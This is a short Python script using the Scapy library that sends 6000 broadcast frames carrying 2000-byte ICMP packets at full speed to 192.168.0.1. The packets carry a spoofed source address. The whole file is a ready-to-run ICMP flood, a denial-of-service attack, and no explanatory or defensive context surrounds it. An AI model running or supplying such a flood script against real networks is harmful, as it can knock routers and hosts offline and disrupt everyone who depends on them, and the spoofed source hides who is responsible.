from scapy.all import *

iface = r"\Device\NPF_{B9105955-11DF-4B54-84DB-7F9A3A7C8C8B}"

print("Sending fast ICMP flood...")
sendp(
    Ether(dst="ff:ff:ff:ff:ff:ff") / IP(src="10.0.0.99", dst="192.168.0.1") / ICMP() / Raw(b"X" * 2000),
    iface=iface,
    count=6000,
    inter=0,
    verbose=1
)
print("Done!")